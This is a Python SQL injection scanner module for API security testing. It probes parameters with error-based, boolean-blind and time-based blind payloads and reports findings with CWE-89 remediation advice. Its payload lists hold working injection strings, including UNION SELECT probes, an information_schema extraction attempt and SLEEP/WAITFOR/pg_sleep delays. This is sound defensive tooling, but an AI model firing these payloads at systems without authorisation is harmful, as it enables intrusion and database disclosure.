"""
SQLi Scanner — OWASP API8:2023 Security Misconfiguration / API3:2023 Injection

Tests query parameters, path parameters, and JSON body fields for:
  - Classic error-based SQLi
  - Boolean-based blind SQLi
  - Time-based blind SQLi
"""
import re
import time
from core.base_scanner import BaseScanner, Vulnerability

# ─────────────────────────────────────────────
# Payload definitions
# ─────────────────────────────────────────────

ERROR_PAYLOADS = [
    "'",
    "\"",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "\" OR \"1\"=\"1",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "1 AND 1=CONVERT(int, (SELECT TOP 1 table_name FROM information_schema.tables))--",
    "'; SELECT SLEEP(0); --",
    "1' UNION SELECT NULL--",
    "1' UNION SELECT NULL,NULL--",
    "1' UNION SELECT NULL,NULL,NULL--",
    "admin'--",
    "' OR 'x'='x",
    "') OR ('1'='1",
]

BOOLEAN_PAYLOADS = [
    ("1 AND 1=1", "1 AND 1=2"),    # (true_payload, false_payload)
    ("1' AND '1'='1", "1' AND '1'='2"),
    ("1 OR 1=1", "1 OR 1=2"),
]

# Time-based payloads: (payload, expected_delay_seconds)
TIME_PAYLOADS = [
    ("'; WAITFOR DELAY '0:0:3'--",  3),   # MSSQL
    ("'; SELECT SLEEP(3)--",         3),   # MySQL
    ("'; SELECT pg_sleep(3)--",      3),   # PostgreSQL
    ("1; WAITFOR DELAY '0:0:3'--",  3),
]

# Patterns that strongly indicate SQL error in response body
DB_ERROR_PATTERNS = [
    re.compile(p, re.IGNORECASE) for p in [
        r"sql syntax",
        r"mysql_fetch",
        r"ORA-\d{5}",
        r"Microsoft OLE DB",
        r"ODBC SQL Server",
        r"SQLite3::",
        r"pg_query",
        r"PostgreSQL.*ERROR",
        r"Warning.*mysql",
        r"Division by zero",
        r"Unclosed quotation mark",
        r"quoted string not properly terminated",
        r"SQLSTATE\[",
    ]
]


class SQLiScanner(BaseScanner):
    MODULE_NAME = "SQLiScanner"

    # ── helpers ──────────────────────────────

    def _inject_param(self, params: dict, key: str, payload: str) -> dict:
        """Return a copy of params with `key` replaced by `payload`."""
        injected = params.copy()
        injected[key] = payload
        return injected

    def _has_db_error(self, text: str) -> bool:
        return any(p.search(text) for p in DB_ERROR_PATTERNS)

    def _baseline(self, method: str, path: str, params: dict,
                  body: dict, headers: dict) -> tuple:
        """Get baseline status code and response for normal request."""
        resp = self._request(method, path, params=params, json=body, headers=headers)
        if resp is None:
            return None, None
        return resp.status_code, resp.text

    # ── test strategies ──────────────────────

    def _test_error_based(self, method: str, path: str, param_key: str,
                          params: dict, body: dict, headers: dict) -> bool:
        """Returns True if a SQL error message is found."""
        for payload in ERROR_PAYLOADS:
            if param_key in params:
                test_params = self._inject_param(params, param_key, payload)
                test_body = body
            else:
                test_params = params
                test_body = {**body, param_key: payload}

            resp = self._request(method, path, params=test_params,
                                 json=test_body, headers=headers)
            if resp and self._has_db_error(resp.text):
                self.logger.debug(f"Error-based SQLi payload: {payload!r}")
                return True, payload
        return False, None

    def _test_boolean_based(self, method: str, path: str, param_key: str,
                            params: dict, body: dict, headers: dict,
                            baseline_status: int) -> tuple:
        """
        Returns (True, payload) if true and false payloads produce different responses.
        """
        for true_pl, false_pl in BOOLEAN_PAYLOADS:
            if param_key in params:
                true_params = self._inject_param(params, param_key, true_pl)
                false_params = self._inject_param(params, param_key, false_pl)
                true_resp  = self._request(method, path, params=true_params,
                                           json=body, headers=headers)
                false_resp = self._request(method, path, params=false_params,
                                           json=body, headers=headers)
            else:
                true_resp  = self._request(method, path, params=params,
                                           json={**body, param_key: true_pl}, headers=headers)
                false_resp = self._request(method, path, params=params,
                                           json={**body, param_key: false_pl}, headers=headers)

            if true_resp is None or false_resp is None:
                continue

            # Different status codes → boolean-based indication
            if true_resp.status_code != false_resp.status_code:
                return True, true_pl
            # Significantly different body lengths (>20% difference)
            len_true = len(true_resp.text)
            len_false = len(false_resp.text)
            if len_true > 0 and abs(len_true - len_false) / len_true > 0.20:
                return True, true_pl
        return False, None

    def _test_time_based(self, method: str, path: str, param_key: str,
                         params: dict, body: dict, headers: dict) -> tuple:
        """Returns (True, payload) if response time matches expected sleep."""
        for payload, expected_delay in TIME_PAYLOADS:
            if param_key in params:
                test_params = self._inject_param(params, param_key, payload)
                test_body = body
            else:
                test_params = params
                test_body = {**body, param_key: payload}

            start = time.time()
            self._request(method, path, params=test_params,
                          json=test_body, headers=headers,
                          timeout=expected_delay + 5)
            elapsed = time.time() - start

            if elapsed >= expected_delay * 0.9:   # 10% tolerance
                return True, payload
        return False, None

    # ── main entry ───────────────────────────

    def run(self, endpoints: list[dict]) -> list[Vulnerability]:
        self.logger.info(f"Starting SQLi scan against {self.target_url} ({len(endpoints)} endpoints)")

        for ep in endpoints:
            method  = ep.get("method", "GET").upper()
            path    = ep.get("path", "/")
            params  = ep.get("params", {})
            body    = ep.get("body", {})
            headers = ep.get("headers", {})

            # Build a unified list of "injectable" keys
            injectable_keys = list(params.keys()) + list(body.keys())
            if not injectable_keys:
                # If no explicit params, try a generic "id" param
                injectable_keys = ["id"]
                params = {"id": "1"}

            baseline_status, baseline_body = self._baseline(
                method, path, params, body, headers)
            if baseline_status is None:
                self.logger.warning(f"Skipping {path} — no baseline response")
                continue

            for key in injectable_keys:
                # 1. Error-based
                found, trigger = self._test_error_based(
                    method, path, key, params, body, headers)
                if found:
                    self._add_vuln(
                        category="API3:2023 - Injection",
                        severity="CRITICAL",
                        endpoint=f"{method} {self.target_url}{path}",
                        method=method,
                        title="SQL Injection (Error-Based)",
                        description=(
                            f"Parameter `{key}` is vulnerable to error-based SQL injection. "
                            f"The server returned a database error message, confirming backend SQL execution."
                        ),
                        evidence=f"Payload: {trigger!r}",
                        remediation=(
                            "Use parameterized queries / prepared statements. "
                            "Never interpolate user input into SQL strings. "
                            "Apply input validation and least-privilege DB accounts."
                        ),
                        cwe="CWE-89",
                        cvss=9.8,
                    )
                    continue  # No need to test further for this key

                # 2. Boolean-based
                found, trigger = self._test_boolean_based(
                    method, path, key, params, body, headers, baseline_status)
                if found:
                    self._add_vuln(
                        category="API3:2023 - Injection",
                        severity="HIGH",
                        endpoint=f"{method} {self.target_url}{path}",
                        method=method,
                        title="SQL Injection (Boolean-Based Blind)",
                        description=(
                            f"Parameter `{key}` shows differential response behavior to boolean "
                            "SQL payloads, indicating blind SQL injection."
                        ),
                        evidence=f"True payload: {trigger!r} produced different response than false payload",
                        remediation=(
                            "Use parameterized queries. Apply strict input whitelisting."
                        ),
                        cwe="CWE-89",
                        cvss=8.5,
                    )
                    continue

                # 3. Time-based
                found, trigger = self._test_time_based(
                    method, path, key, params, body, headers)
                if found:
                    self._add_vuln(
                        category="API3:2023 - Injection",
                        severity="HIGH",
                        endpoint=f"{method} {self.target_url}{path}",
                        method=method,
                        title="SQL Injection (Time-Based Blind)",
                        description=(
                            f"Parameter `{key}` caused a deliberate server-side delay, "
                            "strongly indicating time-based blind SQL injection."
                        ),
                        evidence=f"Payload: {trigger!r} caused response delay ≥ expected sleep",
                        remediation=(
                            "Use parameterized queries. Limit DB permissions. "
                            "Implement WAF rules against sleep/waitfor patterns."
                        ),
                        cwe="CWE-89",
                        cvss=8.5,
                    )

        self.logger.info(
            f"SQLi scan complete — {len(self.vulnerabilities)} finding(s), "
            f"{self.request_count} requests sent"
        )
        return self.vulnerabilities
